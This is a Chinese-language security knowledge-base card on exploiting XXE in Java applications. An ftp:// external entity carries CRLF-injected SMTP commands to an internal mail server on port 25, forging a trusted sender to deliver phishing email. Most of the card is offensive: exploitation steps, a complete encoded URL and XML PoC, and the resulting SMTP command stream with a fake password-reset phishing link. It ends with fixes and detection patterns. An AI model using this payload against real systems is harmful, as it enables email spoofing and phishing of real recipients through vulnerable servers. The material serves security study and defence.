---
id: web-generic-xxe-java-ftp-url-crlf-smtp-injection
title: XXE 外部实体经 Java ftp:// URL 用户信息 CRLF 注入打进 SMTP 25 端口：伪造可信发件人投递任意邮件（钓鱼）
type: scenario
domain: web
path: web/generic/xxe
technique: xxe-java-ftp-url-crlf-smtp-command-injection
tags:
- xxe
- java
- ftp
- crlf
- smtp
- command-injection
- phishing
- external-entity
- protocol-confusion
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1398
  verified_at: '2026-12-19T23:14:53+08:00'
  notes: 已对照原文实验七核对：ftp:// URL userinfo 中加 %0D%0A 截断 USER 并注入 EHLO/MAIL FROM/RCPT TO/DATA/QUIT（sun.net.ftp.impl.FtpClient 连接内网 SMTP 25 端口）的载荷与命令流、伪造可信发件人钓鱼描述均与原文一致；PoC 中域名以 example 占位；原文未给受影响版本，affected_versions 为空正确。
url: /docs/web/generic/xxe/web-generic-xxe-java-ftp-url-crlf-smtp-injection/
draft: false
kb_aliases:
- XXE ftp CRLF SMTP
- SMTP over XXE
- ftp URL 注入 SMTP 命令
- FtpClient CRLF 注入
- XXE 钓鱼邮件
---

## 一句话结论

Java 应用存在 XXE 且解析器允许外部实体时，可把 `SYSTEM` 写成 `ftp://` URL：在 URL 的用户信息（userinfo）里用 `%0D%0A`（CRLF）截断 FTP 的 `USER` 命令，并把 `EHLO / MAIL FROM / RCPT TO / DATA / ... / QUIT` 等 SMTP 命令注入到后续行；URL 的 `@` 之后写内网 SMTP 服务器的地址和 25 端口，Java 的 `sun.net.ftp.impl.FtpClient` 连接该端口后会把整串命令一次发出，SMTP 服务按行执行，攻击者无需 SMTP 认证即可用受信任域名向任意收件人发送带钓鱼链接/附件的邮件，并借可信来源绕过垃圾邮件过滤。

## 原理

- **外部实体解析即协议请求**：XML 解析器把 `<!ENTITY xxe SYSTEM "ftp://...">` 的 URI 交给 Java 的 URL 协议处理器；`ftp://` 由 `sun.net.ftp.impl.FtpClient` 处理，连接建立后会发送 `USER <userinfo 中的用户名>` 命令（随后还有 `PASS` 等 FTP 交互）。
- **userinfo 中的 CRLF 未过滤**：URL 的 user 部分可含 URL 编码的 `%0D%0A`，解码为 CR、LF 后被直接拼进 FTP 命令行写入 socket。FTP 协议本身以 CRLF 分帧，于是 `USER a\r\nEHLO a\r\n...` 变成了多条独立命令行，后面的内容被接收端当作新命令处理——即 CRLF 注入。
- **协议混淆到 SMTP**：URL 形如 `ftp://<userinfo 含全部注入命令>:a@<smtp_host>:25`。FTP 客户端以为自己连的是 FTP 服务器，实际连的是内网 SMTP 的 25 端口。SMTP 是纯文本行协议：第一行 `USER a` 虽然非法（SMTP 回 500），但连接不断，后面的 `EHLO a` → `MAIL FROM:<...>` → `RCPT TO:<...>` → `DATA` → 正文 → `.` → `QUIT` 全部被 SMTP 依次接受，邮件即被投递。
- **为什么能打可信发件人**：SMTP 服务器只按会话里的 `MAIL FROM` 接收信件；攻击流量来自内网 Web 服务器的 IP、`MAIL FROM` 又写成与服务器同域的地址时，更容易通过 SPF/来源信誉检查。正文可放账户重置链接或附件，形成钓鱼。
- **为什么是盲打**：整个攻击只需要解析器去加载实体并发起这一次连接，不需要响应回显，因此无回显 XXE 同样适用。
- **边界**：依赖 JDK 的 FTP URL 处理器对 userinfo 中控制字符的容忍与发送时机；不同 JDK 版本行为可能变化，原文转述的是已公开的研究结论、未附本机复现，置信度按 medium 标注。

## 触发条件

- Java 应用解析攻击者可控 XML，DOCTYPE 与外部实体未被禁用（未设 `disallow-doctype-decl` 等）。
- 解析器进程可访问内网 SMTP 服务器的 25 端口（或别的基于行的文本协议服务）。
- JDK 的 `ftp://` 协议处理器可用（默认存在）；URL 中含控制字符时各版本容错不同，需实测。
- 目标 SMTP 服务器对外来 Web 主机的连接不做强认证限制（内网邮件中继常见）。

## 利用步骤

1. 确认 XXE 注入点：提交 `<!ENTITY % xxe SYSTEM "http://攻击者/...">` 之类实体，观察是否回连/报错即可，无需回显。
2. 确认或猜解内网 SMTP 服务器地址（可用 XXE 外部实体做端口探测，如 `http://mail_host:25` 的错误/响应差异）。
3. 构造 `ftp://` URL：userinfo 以 `a%0D%0A` 开头，逐行写入 `EHLO`、`MAIL FROM`、`RCPT TO`、`DATA`、邮件头、空行、正文、`.`、`QUIT`，行间用 `%0D%0A`，内容中的空格/冒号/小于号/`@` 分别用 `%20` `%3A` `%3C` `%40` 编码；URL 末尾写 `:a@<smtp_host>:25` 把剩余部分作为密码和主机端口。
4. 把整条 URL 放进 `<!ENTITY xxe SYSTEM "...">` 并提交 XML 触发解析。
5. 在收件箱或内网 SMTP 日志确认邮件；正文换成钓鱼链接/附件即可用于社工。

## PoC

URL 形态（原文按行展示，实际是一条 URL，行间为 `%0D%0A`；`%0A` 用于邮件 DATA 内的换行）：

```text
ftp://a%0D%0A
EHLO%20a%0D%0A
MAIL%20FROM%3A%3Csupport%40mail.victim.example%3E%0D%0A
RCPT%20TO%3A%3Cvictim%40example.com%3E%0D%0A
DATA%0D%0A
From%3A%20support%40mail.victim.example%0A
To%3A%20victim%40example.com%0A
Subject%3A%20Reset%20your%20password%0A
%0A
Confirm%20your%20identity%3A%20http%3A%2F%2Fphish.example%2Freset%0A
%0D%0A
.%0D%0A
QUIT%0D%0A
:a@mail.victim.example:25
```

放进 XML 外部实体（合并成一行）：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "ftp://a%0D%0AEHLO%20a%0D%0AMAIL%20FROM%3A%3Csupport%40mail.victim.example%3E%0D%0ARCPT%20TO%3A%3Cvictim%40example.com%3E%0D%0ADATA%0D%0AFrom%3A%20support%40mail.victim.example%0ATo%3A%20victim%40example.com%0ASubject%3A%20Reset%20your%20password%0A%0Ahttp%3A%2F%2Fphish.example%2Freset%0A%0D%0A.%0D%0AQUIT%0D%0A:a@mail.victim.example:25">
]>
<root>&xxe;</root>
```

SMTP 服务最终按行看到的命令流：

```text
USER a
EHLO a
MAIL FROM: <support@mail.victim.example>
RCPT TO: <victim@example.com>
DATA
From: support@mail.victim.example
To: victim@example.com
Subject: Reset your password

Confirm your identity: http://phish.example/reset
.
QUIT
```

## 变体与关联

- 协议混淆目标可换成其他内网明文行协议（如只靠单行命令即可生效的服务），本质是“FTP 客户端 CRLF 注入 + 改连别家端口”。
- 与 FTP 外带不是一回事：本卡是借 `ftp://` 的 CRLF 注入向内网 SMTP 发命令；盲 XXE 用 `ftp://` 把文件内容拼进路径外带见 [[web-generic-xxe-java-ftp-oob-jdk-version]]。
- 内网 SMTP 探测：可先用 [[web-generic-xxe-external-entity-internal-port-scan]] 确认 25 端口开放。
- 基础 XXE 文件读取与 OOB：[[web-generic-xxe-inband-file-read-default-insecure]]、[[web-generic-xxe-oob-exfil]]。
- 边界：若解析器禁用了 `ftp://` 协议处理器、禁用了外部实体，或 SMTP 只接受认证中继，则失败。

## 检测与防御

- **修复**：禁用 DOCTYPE/外部实体（`disallow-doctype-decl=true`、禁 external-general/parameter-entities）；对解析器可用协议做白名单（禁止 `ftp://` 等）。
- **邮件侧**：内网 SMTP 只允许白名单应用主机连接，拒绝来自 Web 服务器网段的未认证发件；启用 SPF/DKIM 并对 `MAIL FROM` 与来源 IP 做校验；对可疑内容的批量外发邮件告警。
- **检测**：XML 请求体出现 `ftp://` 且 userinfo 含 `%0D%0A`/`%0a`/`%0d` 或 `EHLO`、`MAIL FROM`、`RCPT TO` 等关键字；Web 应用进程主动连接 25 端口；SMTP 日志中出现来自业务服务器、`MAIL FROM` 与登录用户不符的会话。
- **加固**：解析器以最小权限运行并限制出站；内网邮件与业务网段隔离。
